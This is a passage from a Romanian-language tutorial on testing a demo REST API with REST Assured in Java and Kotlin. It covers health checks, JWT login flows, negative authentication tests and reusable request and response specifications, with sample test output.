</dependencies>
```

> 💡 Știai că? Pe 27 noiembrie 2026 a apărut **REST Assured 7.0.0**, o versiune majoră care trimite cererile cu clientul HTTP al JDK-ului, nu mai depinde de Groovy și cere să alegi explicit un „motor” pentru căile JSON (`json-path-gpath` sau `json-path-jayway`). Are și schimbări incompatibile. În acest curs folosim **REST Assured 6.3.0** (23 octombrie 2026), ultima versiune din linia 6, care pregătește deja migrarea: tot ce scoate 7.0 are în 6.3 un înlocuitor, iar vechile metode sunt marcate „deprecated”. Sintaxa `given / when / then` pe care o înveți aici rămâne aceeași în 7.0.

#### 🧪 Exercițiu de reflexie

Alege o aplicație pe care o testezi (sau o folosești zilnic). Deschide DevTools → Network și fă o acțiune simplă (un login, un „like”). Câte cereri API vezi? Ce coduri de stare? Care dintre ele ai putea testa direct, fără să mai deschizi browserul?


---

### ⚡ Mini-Lab Cap. 1: Metode HTTP Idempotente (isIdempotentMethod)

<JavaKotlinCompiler
  challenge-id="jvm-s6-ch1"
  :title="jvm_s6_ch1_title"
  :description="jvm_s6_ch1_description"
  :initial-java="jvm_s6_ch1_initialJava"
  :initial-kotlin="jvm_s6_ch1_initialKotlin"
  :java-solution="jvm_s6_ch1_javaSolution"
  :kotlin-solution="jvm_s6_ch1_kotlinSolution"
  :hint="jvm_s6_ch1_hint"
  :test-cases="jvm_s6_ch1_tests"
/>

---

## **Capitolul 2: Primul test – given / when / then 🧭**

**🧠 Perspectivă**

În Sesiunea 5 ai văzut tiparul Arrange – Act – Assert. REST Assured îl transformă într-un limbaj aproape natural: **given** (ce trimit), **when** (ce acțiune fac), **then** (ce aștept). E același tipar ca în scenariile BDD din QA Manual (Given/When/Then din Gherkin), doar că aici rulează direct pe server.

### 2.1 Cele trei cuvinte magice

![Fig. 4 — given / when / then: aceeași idee, două sintaxe](/images/sessions/java-kotlin-for-testing/jk_s6/fig03_given_when_then.png)

*Fig. 4 — given / when / then: aceeași idee, două sintaxe:*

- **given (verde):** construiești cererea – adresa de bază, header-ele, token-ul, corpul.
- **when (albastru):** alegi metoda și calea – `get("/health")`, `post("/posts")`.
- **then (roșu):** verifici răspunsul – codul, tipul conținutului, câmpurile din corp, timpul.
- **În Kotlin**, modulul `kotlin-extensions` oferă funcțiile `Given { } When { } Then { }`, cu majusculă, pentru că `when` e cuvânt rezervat în Kotlin.

### 2.2 Primul test: „serverul e sănătos?”

Cel mai simplu test de API util e un **health check**: înainte de orice altceva, verifici că serviciul răspunde și că baza de date e conectată. Dacă acest test pică, nu are rost să rulezi celelalte 200.

```java
package eu.qualiadept.jvm.s6.api;

import io.restassured.http.ContentType;
import org.junit.jupiter.api.Test;

import static io.restassured.RestAssured.given;
import static org.hamcrest.Matchers.*;

class HealthCheckTest {

    static final String BASE_URI = "https://apps.qualiadept.eu";
    static final String BASE_PATH = "/hapifyme/api/v1";

    @Test
    void healthEndpointReportsHealthyDatabase() {
        given()
            .baseUri(BASE_URI)
            .basePath(BASE_PATH)
            .accept(ContentType.JSON)
        .when()
            .get("/health")
        .then()
            .statusCode(200)
            .contentType(ContentType.JSON)
            .body("success", equalTo(true))
            .body("data.status", equalTo("healthy"))
            .body("data.database", equalTo("connected"))
            .time(lessThan(2000L));
    }
}

```

Rezultatul rulării în Java:

```text
└─ HealthCheckTest
   ├─ healthEndpointReportsHealthyDatabase() ✔
Tests run: 1, Failures: 0, Errors: 0, Skipped: 0
```

Același test în Kotlin, cu Kotest și extensiile REST Assured:

```kotlin
package eu.qualiadept.jvm.s6.api

import io.kotest.core.spec.style.FunSpec
import io.restassured.http.ContentType
import io.restassured.module.kotlin.extensions.Given
import io.restassured.module.kotlin.extensions.Then
import io.restassured.module.kotlin.extensions.When
import org.hamcrest.Matchers.equalTo
import org.hamcrest.Matchers.lessThan

const val BASE_URI = "https://apps.qualiadept.eu"
const val BASE_PATH = "/hapifyme/api/v1"

class HealthCheckSpec : FunSpec({

    test("health endpoint reports a healthy database") {
        Given {
            baseUri(BASE_URI)
            basePath(BASE_PATH)
            accept(ContentType.JSON)
        } When {
            get("/health")
        } Then {
            statusCode(200)
            contentType(ContentType.JSON)
            body("success", equalTo(true))
            body("data.status", equalTo("healthy"))
            body("data.database", equalTo("connected"))
            time(lessThan(2000L))
        }
    }
})

```

Rezultatul rulării în Kotlin:

```text
└─ HealthCheckSpec
   ├─ health endpoint reports a healthy database ✔
Tests run: 1, Failures: 0, Errors: 0, Skipped: 0
```

> 💡 Știai că? Serverele online pe care am rulat exemplele (Compiler Explorer pentru Java 21 și Kotlin Playground pentru Kotlin 2.0.21) nu au REST Assured, JUnit sau Kotest și nu pot accesa hapifyMe. Ca să-ți arăt rezultate reale, nu inventate, am procedat în doi pași. Întâi am trimis cererile **live** la hapifyMe și am înregistrat răspunsurile exacte (coduri, corpuri, timpi). Apoi am scris un mini-REST-Assured QualiAdept care răspunde cu acele înregistrări și imită exact API-ul folosit aici (`given`, `body`, `statusCode`, `extract`, specificații, schemă). Codul de test pe care îl vezi a fost compilat și rulat pe Java 21 și Kotlin 2.0.21, iar ieșirile sunt cele obținute. În proiectul tău Maven, aceleași teste rulează cu REST Assured adevărat, direct pe hapifyMe.

### 2.3 Ce se întâmplă, pas cu pas

Să citim testul Java rând cu rând, ca pe o cerere reală:

1. **`given()`** pornește construcția cererii.
2. **`.baseUri(...)` și `.basePath(...)`** fixează adresa: `https://apps.qualiadept.eu` + `/hapifyme/api/v1`.
3. **`.accept(ContentType.JSON)`** trimite header-ul `Accept: application/json`.
4. **`.when().get("/health")`** trimite cererea `GET` la `.../api/v1/health`.
5. **`.then()`** începe verificările pe răspuns.
6. **`.statusCode(200)`** verifică codul de stare.
7. **`.contentType(ContentType.JSON)`** verifică header-ul `Content-Type` (`application/json; charset=utf-8` se potrivește).
8. **`.body("data.status", equalTo("healthy"))`** navighează în JSON cu o cale (`data` → `status`) și compară valoarea cu un *matcher* Hamcrest.
9. **`.time(lessThan(2000L))`** verifică că răspunsul a venit în mai puțin de 2 secunde.

Căile din `body(...)` folosesc sintaxa **GPath** (moștenită din Groovy): punctul coboară în obiecte, `[0]` alege un element dintr-o listă, iar `data.size()` îți dă numărul de elemente. Matcher-ele vin din biblioteca **Hamcrest**: `equalTo`, `notNullValue`, `containsString`, `hasKey`, `hasItem`, `lessThan`, `startsWith` și multe altele.

| Ce verifici | Metoda REST Assured | Exemplu |
|---|---|---|
| codul de stare | `statusCode(...)` | `statusCode(201)` |
| tipul conținutului | `contentType(...)` | `contentType(ContentType.JSON)` |
| un header | `header(nume, matcher)` | `header("Content-Type", containsString("json"))` |
| un câmp din corp | `body(cale, matcher)` | `body("data.id", notNullValue())` |
| mai multe câmpuri | `body(cale1, m1, cale2, m2)` | `body("data.body", equalTo("x"), "data.is_edited", equalTo(true))` |
| timpul de răspuns | `time(matcher)` | `time(lessThan(800L))` |
| o valoare pentru pasul următor | `extract().path(cale)` | `extract().path("data.token")` |

#### ⚔️ Compară Java vs. Kotlin

| Aspect | ☕ Java (REST Assured clasic) | 🟣 Kotlin (`kotlin-extensions`) |
|---|---|---|
| Structura | lanț de metode: `given().….when().….then().…` | blocuri: `Given { } When { } Then { }` |
| De ce majuscule | — | `when` este cuvânt rezervat în Kotlin |
| Import-uri | `import static io.restassured.RestAssured.given;` | `import io.restassured.module.kotlin.extensions.Given` (și `When`, `Then`, `Extract`) |
| Extragerea unei valori | `.extract().path("data.token")` | `Extract { path("data.token") }` cu tipul declarat: `val token: String = …` |
| Lizibilitate | lanțuri lungi, punct la început de rând | fiecare bloc e o secțiune clară |

#### 🕵️ Ochiul de Tester: testul de sănătate rulează primul

În pipeline-urile reale, health check-ul rulează **înainte** de restul suitei, ca un „gardian”. Dacă `/health` răspunde `503` sau `database: "disconnected"`, nu mai rulezi cele 200 de teste care ar pica toate cu mesaje confuze. Raportezi o singură problemă clară: „mediul de test nu e disponibil”. Vei vedea în Sesiunea 8 cum se configurează asta în GitHub Actions.

#### 🧪 Exercițiu de reflexie

Testul nostru verifică `data.database` = `"connected"`, dar nu verifică `data.latency_ms`. Ar avea sens o aserțiune pe acest câmp? Ce prag ai alege și ce risc ar aduce un prag prea strict?


---

### ⚡ Mini-Lab Cap. 2: Verificare Healthcheck API (isHealthOk)

<JavaKotlinCompiler
  challenge-id="jvm-s6-ch2"
  :title="jvm_s6_ch2_title"
  :description="jvm_s6_ch2_description"
  :initial-java="jvm_s6_ch2_initialJava"
  :initial-kotlin="jvm_s6_ch2_initialKotlin"
  :java-solution="jvm_s6_ch2_javaSolution"
  :kotlin-solution="jvm_s6_ch2_kotlinSolution"
  :hint="jvm_s6_ch2_hint"
  :test-cases="jvm_s6_ch2_tests"
/>

---

## **Capitolul 3: Autentificare – token-uri, header-e și teste negative 🔐**

**🧠 Perspectivă**

În QA Manual (Sesiunea 9) ai salvat un token într-o variabilă de mediu Postman și l-ai folosit în cererile următoare. Aici facem același lucru în cod: obținem token-ul printr-un login, îl extragem din răspuns și îl trimitem mai departe. Dar la fel de important ca fluxul „fericit” este cel negativ: un API care acceptă cereri fără token, sau cu un token greșit, are un defect de securitate, nu doar un bug.

### 3.1 Fluxul de autentificare cu JWT

hapifyMe folosește token-uri **JWT** (JSON Web Token) trimise în header-ul `Authorization`, cu schema **Bearer**: `Authorization: Bearer eyJhbGciOi…`. Token-ul se obține la înregistrare (`POST /auth/register`) sau la login (`POST /auth/login`) și e valabil 30 de zile (`expires_in: 2592000` secunde).

![Fig. 5 — Fluxul de autentificare cu token JWT](/images/sessions/java-kotlin-for-testing/jk_s6/fig05_token_flow.png)

*Fig. 5 — Fluxul de autentificare cu token JWT:*

- **Pașii de sus:** login cu e-mail și parolă → răspuns `200` cu `data.token` → header-ul `Authorization: Bearer …` → `GET /auth/me` întoarce profilul.
- **Tabelul de jos:** ce am primit live de la hapifyMe pentru header-e greșite.
- **Observă rândul cu `bearer` scris cu literă mică:** serverul l-a acceptat (`200`). E un comportament corect, pentru că standardul HTTP (RFC 7235) spune că numele schemei de autentificare nu ține cont de majuscule.
- **Contul închis** primește `403`, nu `401`: utilizatorul e identificat, dar nu mai are voie.

![Foto 3 — Lacăt și cheie: token-ul este cheia temporară primită după login](/images/sessions/java-kotlin-for-testing/photos/jk_s6_padlock.jpg)

*Foto 3 — Lacăt și cheie: token-ul este cheia temporară primită după login. Sursa: Shillings1005, Wikimedia Commons, licență CC BY-SA 4.0*

### 3.2 Teste negative: fără token, token greșit, header greșit

Începem cu ce nu trebuie să meargă. Un test negativ bun verifică **și codul, și mesajul**: un `401` cu mesajul greșit poate ascunde o problemă.

```java
package eu.qualiadept.jvm.s6.api;

import org.junit.jupiter.api.Test;

import static io.restassured.RestAssured.given;
import static org.hamcrest.Matchers.*;

class AuthNegativeTest {

    static final String URI = "https://apps.qualiadept.eu";
    static final String PATH = "/hapifyme/api/v1";

    @Test
    void meWithoutTokenIs401() {
        given().baseUri(URI).basePath(PATH)
        .when().get("/auth/me")
        .then()
            .statusCode(401)
            .body("success", equalTo(false))
            .body("message", containsString("Missing Bearer token"));
    }

    @Test
    void bearerWithoutSpaceIs401() {
        given().baseUri(URI).basePath(PATH)
            .header("Authorization", "Bearer" + "eyJhbGciOiJIUzI1NiJ9.abc.def")
        .when().get("/auth/me")
        .then()
            .statusCode(401);
    }

    @Test
    void invalidTokenIs401() {
        given().baseUri(URI).basePath(PATH)
            .auth().oauth2("abc.def.ghi")
        .when().get("/auth/me")
        .then()
            .statusCode(401)
            .body("message", equalTo("Unauthorized: Invalid or expired token"));
    }
}

```

```text
└─ AuthNegativeTest
   ├─ bearerWithoutSpaceIs401() ✔
   ├─ invalidTokenIs401() ✔
   ├─ meWithoutTokenIs401() ✔
Tests run: 3, Failures: 0, Errors: 0, Skipped: 0
```

Observă două detalii din cod:

- **`.auth().oauth2(token)`** este scurtătura REST Assured pentru header-ul `Authorization: Bearer <token>`. Numele vine din standardul OAuth 2.0, care a definit schema Bearer.
- **Testul `bearerWithoutSpaceIs401`** reproduce o greșeală reală, foarte des întâlnită în cod de automatizare: `"Bearer" + token`, fără spațiu. Serverul nu recunoaște header-ul și răspunde `401`, cu același mesaj ca atunci când header-ul lipsește complet.

În Kotlin, cele patru variante greșite devin un singur test parametrizat, cu `withData` din Sesiunea 5:

```kotlin
package eu.qualiadept.jvm.s6.api

import io.kotest.core.spec.style.FunSpec
import io.kotest.datatest.withData
import io.restassured.module.kotlin.extensions.Given
import io.restassured.module.kotlin.extensions.Then
import io.restassured.module.kotlin.extensions.When
import org.hamcrest.Matchers.startsWith

data class BadHeader(val label: String, val value: String?) {
    override fun toString() = label
}

class AuthNegativeSpec : FunSpec({

    val badHeaders = listOf(
        BadHeader("no Authorization header", null),
        BadHeader("Bearer without space", "Bearer" + "eyJhbGciOiJIUzI1NiJ9.abc.def"),
        BadHeader("Basic instead of Bearer", "Basic dXNlcjpwYXNz"),
        BadHeader("unknown token", "Bearer abc.def.ghi"),
    )

    context("GET /auth/me rejects a bad Authorization header") {
        withData(badHeaders) { bad ->
            Given {
                baseUri("https://apps.qualiadept.eu")
                basePath("/hapifyme/api/v1")
                if (bad.value != null) header("Authorization", bad.value) else this
            } When {
                get("/auth/me")
            } Then {
                statusCode(401)
                body("message", startsWith("Unauthorized"))
            }
        }
    }
})

```

```text
└─ AuthNegativeSpec
   ├─ GET /auth/me rejects a bad Authorization header -- no Authorization header ✔
   ├─ GET /auth/me rejects a bad Authorization header -- Bearer without space ✔
   ├─ GET /auth/me rejects a bad Authorization header -- Basic instead of Bearer ✔
   ├─ GET /auth/me rejects a bad Authorization header -- unknown token ✔
Tests run: 4, Failures: 0, Errors: 0, Skipped: 0
```

### 3.3 Fluxul complet: înregistrare → login → profil

Acum scenariul pozitiv, care leagă trei cereri. Valoarea `data.token` din răspunsul de login e **extrasă** și folosită în cererea următoare. Acesta e tiparul pe care îl vei folosi în aproape orice test de API autentificat.

```java
package eu.qualiadept.jvm.s6.api;

import io.restassured.http.ContentType;
import org.junit.jupiter.api.Test;

import java.util.Map;

import static io.restassured.RestAssured.given;
import static org.hamcrest.Matchers.*;

class LoginFlowTest {

    static final String URI = "https://apps.qualiadept.eu";
    static final String PATH = "/hapifyme/api/v1";

    @Test
    void registerThenLoginThenReadProfile() {
        String email = "qa.jk.s6." + System.nanoTime() + "@qualiadept.eu";

        given().baseUri(URI).basePath(PATH).contentType(ContentType.JSON)
            .body(Map.of("first_name", "QA", "last_name", "Sesiunea6",
                         "email", email, "password", "QaS6pass2026"))
        .when().post("/auth/register")
        .then()
            .statusCode(201)
            .body("data.token_type", equalTo("Bearer"))
            .body("data.expires_in", equalTo(2592000));

        String token = given().baseUri(URI).basePath(PATH).contentType(ContentType.JSON)
            .body(Map.of("log_email", email, "log_password", "QaS6pass2026"))
        .when().post("/auth/login")
        .then()
            .statusCode(200)
            .body("data.token", notNullValue())
            .extract().path("data.token");

        given().baseUri(URI).basePath(PATH)
            .auth().oauth2(token)
        .when().get("/auth/me")
        .then()
            .statusCode(200)
            .body("data.user.email", equalTo(email))
            .body("data.user.username", equalTo("qa_sesiunea6"))
            .body("data.user.counts", hasKey("unread_messages"));

        System.out.println("token starts with: " + token.substring(0, 20) + "...");
    }
}

```

```text
└─ LoginFlowTest
token starts with: eyJhbGciOiJIUzI1NiJ9...
   ├─ registerThenLoginThenReadProfile() ✔
Tests run: 1, Failures: 0, Errors: 0, Skipped: 0
```

```kotlin
package eu.qualiadept.jvm.s6.api

import io.kotest.core.spec.style.FunSpec
import io.kotest.matchers.shouldBe
import io.restassured.http.ContentType
import io.restassured.module.kotlin.extensions.Extract
import io.restassured.module.kotlin.extensions.Given
import io.restassured.module.kotlin.extensions.Then
import io.restassured.module.kotlin.extensions.When
import org.hamcrest.Matchers.equalTo

class LoginFlowSpec : FunSpec({

    val email = "qa.jk.s6.${System.nanoTime()}@qualiadept.eu"

    test("register, log in and read the profile with the token") {
        Given {
            baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1")
            contentType(ContentType.JSON)
            body(mapOf("first_name" to "QA", "last_name" to "Sesiunea6",
                       "email" to email, "password" to "QaS6pass2026"))
        } When {
            post("/auth/register")
        } Then {
            statusCode(201)
        }

        val token: String = Given {
            baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1")
            contentType(ContentType.JSON)
            body(mapOf("log_email" to email, "log_password" to "QaS6pass2026"))
        } When {
            post("/auth/login")
        } Then {
            statusCode(200)
        } Extract {
            path("data.token")
        }

        val username: String = Given {
            baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1")
            auth().oauth2(token)
        } When {
            get("/auth/me")
        } Then {
            statusCode(200)
            body("data.user.email", equalTo(email))
        } Extract {
            path("data.user.username")
        }

        username shouldBe "qa_sesiunea6"
        println("token starts with: ${token.take(20)}...")
    }
})

```

```text
└─ LoginFlowSpec
token starts with: eyJhbGciOiJIUzI1NiJ9...
   ├─ register, log in and read the profile with the token ✔
Tests run: 1, Failures: 0, Errors: 0, Skipped: 0
```

Câteva lucruri pe care le-am aflat din răspunsurile reale:

| Observație | Ce înseamnă pentru test |
|---|---|
| `POST /auth/register` întoarce **201** și direct un token | poți sări peste login în testele care au nevoie doar de un utilizator nou |
| `username` e generat din nume: „QA Sesiunea6” → `qa_sesiunea6` | regula de business merită un test separat (diacritice? nume duplicate?) |
| login-ul folosește câmpurile `log_email` și `log_password`, nu `email`/`password` | numele câmpurilor diferă între endpoint-uri: citește documentația, nu ghici |
| `expires_in` = 2.592.000 s (30 de zile) | un test de expirare a token-ului nu e practic live; se testează cu un token generat special |

#### 💡 Analogia QualiAdept: „Brățara de la festival”

La intrarea într-un festival îți arăți biletul o singură dată (login-ul) și primești o brățară (token-ul). De acolo, la fiecare scenă arăți doar brățara. Organizatorii nu te mai întreabă cine ești, verifică doar dacă brățara e validă și neexpirată. Un test de securitate verifică exact asta: că paza oprește pe cineva fără brățară, cu o brățară falsă sau cu una a cuiva care a fost dat afară (contul închis, `403`).

### 3.4 Unde ții credențialele

În exemplele din curs parola e scrisă în cod, ca să fie ușor de urmărit. Într-un proiect real nu o pui niciodată acolo:

- **Local:** variabile de mediu (`System.getenv("HAPIFY_PASSWORD")`) sau un fișier `.env` exclus din Git prin `.gitignore`.
- **În CI:** secretele pipeline-ului (Sesiunea 8: `secrets.HAPIFY_PASSWORD` în GitHub Actions).
- **Token-ul:** nu îl afișa întreg în log-uri. Uită-te în ieșirea de mai sus: am tipărit doar primele 20 de caractere (`eyJhbGciOiJIUzI1NiJ9...`).

> 💡 Știai că? Primul segment al unui JWT, `eyJhbGciOiJIUzI1NiJ9`, nu e criptat, e doar codificat Base64. Decodat, înseamnă `{"alg":"HS256"}`: algoritmul de semnătură. Partea a doua conține datele utilizatorului (tot necriptate), iar a treia e semnătura. De aceea un JWT nu trebuie să conțină niciodată parole sau date sensibile.

#### ⚔️ Compară Java vs. Kotlin

| Aspect | ☕ Java | 🟣 Kotlin |
|---|---|---|
| Token Bearer | `.auth().oauth2(token)` | `auth().oauth2(token)` în blocul `Given` |
| Extragere | `.extract().path("data.token")` → `String` (tip dedus din atribuire) | `Extract { path("data.token") }` cu `val token: String` |
| Mai multe cazuri negative | metode separate sau `@ParameterizedTest` | `withData(listOf(...))` cu un `data class` pentru fiecare caz |
| E-mail unic | `"qa." + System.nanoTime() + "@qualiadept.eu"` | `"qa.${System.nanoTime()}@qualiadept.eu"` (string template) |

#### 🕵️ Ochiul de Tester: 401 sau 403?

Cele două coduri se confundă des, inclusiv de programatori. **401 Unauthorized** înseamnă „nu știu cine ești” (lipsește token-ul sau e invalid). **403 Forbidden** înseamnă „știu cine ești, dar nu ai voie” (postarea altcuiva, cont închis). hapifyMe le folosește corect: `GET /auth/me` fără token dă `401`, `DELETE` pe postarea altcuiva dă `403`. Dacă într-un proiect vezi `403` pentru un token lipsă sau `401` pentru o resursă interzisă, raportează-l: clientul (aplicația mobilă, frontend-ul) va trata greșit eroarea, de exemplu va deloga utilizatorul când nu trebuie.

#### 🧪 Exercițiu de reflexie

Lista noastră de header-e greșite are patru cazuri. Ce alte variante ar trebui să încerce un tester? Gândește-te la un token expirat, la un token valid cu un caracter schimbat în semnătură, la două header-e `Authorization` în aceeași cerere și la un token foarte lung.


---

### ⚡ Mini-Lab Cap. 3: Constructor Header Bearer JWT (buildBearerHeader)

<JavaKotlinCompiler
  challenge-id="jvm-s6-ch3"
  :title="jvm_s6_ch3_title"
  :description="jvm_s6_ch3_description"
  :initial-java="jvm_s6_ch3_initialJava"
  :initial-kotlin="jvm_s6_ch3_initialKotlin"
  :java-solution="jvm_s6_ch3_javaSolution"
  :kotlin-solution="jvm_s6_ch3_kotlinSolution"
  :hint="jvm_s6_ch3_hint"
  :test-cases="jvm_s6_ch3_tests"
/>

---

## **Capitolul 4: Specificații reutilizabile – scrii o dată, folosești peste tot ♻️**

**🧠 Perspectivă**

După trei capitole, testele noastre repetă aceleași patru rânduri: `baseUri`, `basePath`, `contentType`, `oauth2(token)`. În Sesiunea 4 ai învățat că duplicarea e semnul că lipsește o abstracție. REST Assured are pentru asta **specificațiile**: obiecte care descriu o dată ce are în comun o cerere sau un răspuns.

### 4.1 `RequestSpecification` și `ResponseSpecification`

O **specificație de cerere** strânge tot ce trimiți de obicei: adresa, tipul conținutului, header-ele, token-ul. O **specificație de răspuns** strânge ce aștepți de obicei: codul de stare, tipul conținutului, `success: true` și un timp maxim. Le construiești cu `RequestSpecBuilder` și `ResponseSpecBuilder`, apoi le aplici cu `.spec(...)`.

![Fig. 6 — Specificații reutilizabile: scrii o dată, folosești în 50 de teste](/images/sessions/java-kotlin-for-testing/jk_s6/fig06_specs.png)

*Fig. 6 — Specificații reutilizabile: scrii o dată, folosești în 50 de teste:*

- **Stânga sus, `RequestSpecBuilder`:** adresa de bază, `Content-Type: JSON` și header-ul `Authorization: Bearer`.
- **Stânga jos, `ResponseSpecBuilder`:** codul de stare, JSON cu `success = true` și timpul sub 2000 ms.
- **În dreapta, testele:** fiecare cere doar specificația potrivită și adaugă verificările proprii.
- **Concluzia de jos:** dacă se schimbă URL-ul mediului sau SLA-ul, modifici un singur fișier, nu 50.

```java
package eu.qualiadept.jvm.s6.api;

import io.restassured.builder.RequestSpecBuilder;
import io.restassured.builder.ResponseSpecBuilder;
import io.restassured.http.ContentType;
import io.restassured.specification.RequestSpecification;
import io.restassured.specification.ResponseSpecification;
import org.junit.jupiter.api.BeforeAll;
import org.junit.jupiter.api.Test;

import java.util.Map;

import static io.restassured.RestAssured.given;
import static org.hamcrest.Matchers.*;

final class HapifySpecs {
    private HapifySpecs() {}

    static RequestSpecification anonymous() {
        return new RequestSpecBuilder()
            .setBaseUri("https://apps.qualiadept.eu")
            .setBasePath("/hapifyme/api/v1")
            .setContentType(ContentType.JSON)
            .setAccept(ContentType.JSON)
            .build();
    }

    static RequestSpecification authenticated(String token) {
        return new RequestSpecBuilder()
            .setBaseUri("https://apps.qualiadept.eu")
            .setBasePath("/hapifyme/api/v1")
            .setContentType(ContentType.JSON)
            .addHeader("Authorization", "Bearer " + token)
            .build();
    }

    static ResponseSpecification okJson(int status) {
        return new ResponseSpecBuilder()
            .expectStatusCode(status)
            .expectContentType(ContentType.JSON)
            .expectBody("success", equalTo(true))
            .expectResponseTime(lessThan(2000L))
            .build();
    }
}

class SpecsTest {

    static String token;

    @BeforeAll
    static void login() {
        String email = "qa.specs." + System.nanoTime() + "@qualiadept.eu";
        token = given().spec(HapifySpecs.anonymous())
            .body(Map.of("first_name", "QA", "last_name", "Specs", "email", email, "password", "QaS6pass2026"))
        .when().post("/auth/register")
        .then().spec(HapifySpecs.okJson(201))
            .extract().path("data.token");
    }

    @Test
    void profileUsesSharedSpecs() {
        given().spec(HapifySpecs.authenticated(token))
        .when().get("/auth/me")
        .then().spec(HapifySpecs.okJson(200))
            .body("data.user.username", equalTo("qa_specs"));
    }

    @Test
    void healthUsesSharedSpecs() {
        given().spec(HapifySpecs.anonymous())
        .when().get("/health")
        .then().spec(HapifySpecs.okJson(200));
    }
}

```

```text
└─ SpecsTest
   ├─ healthUsesSharedSpecs() ✔
   ├─ profileUsesSharedSpecs() ✔
Tests run: 2, Failures: 0, Errors: 0, Skipped: 0
```

În Kotlin, `HapifySpecs` devine un `object` (singleton) cu funcții, iar construcția comună stă într-o funcție privată `base()`:

```kotlin
package eu.qualiadept.jvm.s6.api

import io.kotest.core.spec.style.FunSpec
import io.restassured.builder.RequestSpecBuilder
import io.restassured.builder.ResponseSpecBuilder
import io.restassured.http.ContentType
import io.restassured.module.kotlin.extensions.Extract
import io.restassured.module.kotlin.extensions.Given
import io.restassured.module.kotlin.extensions.Then
import io.restassured.module.kotlin.extensions.When
import io.restassured.specification.RequestSpecification
import io.restassured.specification.ResponseSpecification
import org.hamcrest.Matchers.equalTo
import org.hamcrest.Matchers.lessThan

object HapifySpecs {
    private fun base() = RequestSpecBuilder()
        .setBaseUri("https://apps.qualiadept.eu")
        .setBasePath("/hapifyme/api/v1")
        .setContentType(ContentType.JSON)

    fun anonymous(): RequestSpecification = base().build()

    fun authenticated(token: String): RequestSpecification =
        base().addHeader("Authorization", "Bearer $token").build()

    fun okJson(status: Int): ResponseSpecification = ResponseSpecBuilder()
        .expectStatusCode(status)
        .expectContentType(ContentType.JSON)
        .expectBody("success", equalTo(true))
        .expectResponseTime(lessThan(2000L))
        .build()
}

class SpecsSpec : FunSpec({

    lateinit var token: String

    beforeSpec {
        token = Given {
            spec(HapifySpecs.anonymous())
            body(mapOf("first_name" to "QA", "last_name" to "Specs",
                       "email" to "qa.specs.${System.nanoTime()}@qualiadept.eu", "password" to "QaS6pass2026"))
        } When {
            post("/auth/register")
        } Then {
            spec(HapifySpecs.okJson(201))
        } Extract {
            path("data.token")
        }
    }

    test("profile uses the shared specs") {
        Given { spec(HapifySpecs.authenticated(token)) } When { get("/auth/me") } Then {
            spec(HapifySpecs.okJson(200))
            body("data.user.username", equalTo("qa_specs"))
        }
    }

    test("health uses the shared specs") {
        Given { spec(HapifySpecs.anonymous()) } When { get("/health") } Then { spec(HapifySpecs.okJson(200)) }
    }
})

```

```text
└─ SpecsSpec
   ├─ profile uses the shared specs ✔
   ├─ health uses the shared specs ✔
Tests run: 2, Failures: 0, Errors: 0, Skipped: 0
```

### 4.2 Ce pui și ce nu pui într-o specificație

| În specificație (comun tuturor testelor) | În test (specific scenariului) |
|---|---|
| adresa de bază, calea API-ului | calea endpoint-ului (`/posts/{id}`) |
| `Content-Type`, `Accept` | corpul cererii |
| token-ul, prin `authenticated(token)` | parametrii de query (`?page=2`) |
| codul de stare așteptat, `success: true` | valorile concrete din corp (`data.body`) |
| pragul de timp (SLA) | aserțiunile de business |

O regulă practică: dacă o verificare apare în mai mult de trei teste, mut-o în specificație. Dacă apare într-unul singur, las-o în test, ca să se vadă clar ce verifică.

### 4.3 De la specificații la un client API

Într-un framework mai mare, specificațiile sunt primul pas spre un **client API**: o clasă cu metode cu nume de business (`login(email, parolă)`, `createPost(text)`, `deletePost(id)`) care ascund detaliile HTTP. Testele devin atunci propoziții: „creez o postare, o șterg, verific că nu mai există”. Vom construi acest strat în proiectul final, în Sesiunea 8, peste `HapifySpecs`. În această sesiune rămânem intenționat la nivelul REST Assured, ca să vezi exact ce se trimite și ce se verifică.

#### 💡 Analogia QualiAdept: „Ștampila de pe plic”

Un birou care trimite zilnic sute de scrisori nu scrie de mână adresa expeditorului pe fiecare plic. Are o ștampilă. Specificația este ștampila: aplici dintr-o mișcare tot ce e comun și scrii de mână doar ce e diferit la fiecare scrisoare (destinatarul, conținutul).

#### ⚔️ Compară Java vs. Kotlin

| Aspect | ☕ Java | 🟣 Kotlin |
|---|---|---|
| Container pentru specificații | clasă `final` cu constructor privat și metode `static` | `object HapifySpecs` |
| Cod comun | duplicat în `anonymous()` și `authenticated()` (sau o metodă privată) | `private fun base() = RequestSpecBuilder()…` |
| Pregătire o dată pe clasă | `@BeforeAll static void login()` | `beforeSpec { }` |
| Variabilă inițializată mai târziu | câmp `static String token;` | `lateinit var token: String` |

#### 🕵️ Ochiul de Tester: specificația poate ascunde o verificare

Specificația `okJson(201)` verifică și `success: true`, și timpul sub 2 secunde. E comod, dar dacă un test pică, mesajul vine din specificație, nu din test. Când citești un raport de eroare, uită-te și la specificația folosită. Iar când o modifici (de exemplu, coborî pragul de timp), rulează toată suita: schimbi, de fapt, 50 de teste deodată.

#### 🧪 Exercițiu de reflexie

Ce s-ar întâmpla dacă `HapifySpecs.authenticated(token)` ar fi construită o singură dată, ca o constantă statică, cu token-ul primului utilizator? Gândește-te la teste rulate în paralel și la un test care închide contul.


---

### ⚡ Mini-Lab Cap. 4: Rută API Versiune (buildApiRoute)

<JavaKotlinCompiler
  challenge-id="jvm-s6-ch4"
  :title="jvm_s6_ch4_title"
  :description="jvm_s6_ch4_description"
  :initial-java="jvm_s6_ch4_initialJava"
  :initial-kotlin="jvm_s6_ch4_initialKotlin"
  :java-solution="jvm_s6_ch4_javaSolution"
  :kotlin-solution="jvm_s6_ch4_kotlinSolution"
  :hint="jvm_s6_ch4_hint"
  :test-cases="jvm_s6_ch4_tests"
/>

---

## **Capitolul 5: Din JSON în obiecte – serializare cu Jackson, Gson și kotlinx.serialization 🔄**

**🧠 Perspectivă**

În Sesiunea 4 ai construit records (Java) și data classes (Kotlin) pentru payload-uri de test. Acum le legăm de API: un răspuns JSON devine automat un obiect cu care lucrezi tipizat (`post.addedBy().username()`), iar un obiect devine automat corpul JSON al cererii. Acest proces se numește **serializare** (obiect → JSON) și **deserializare** (JSON → obiect).

### 5.1 De ce obiecte și nu căi?

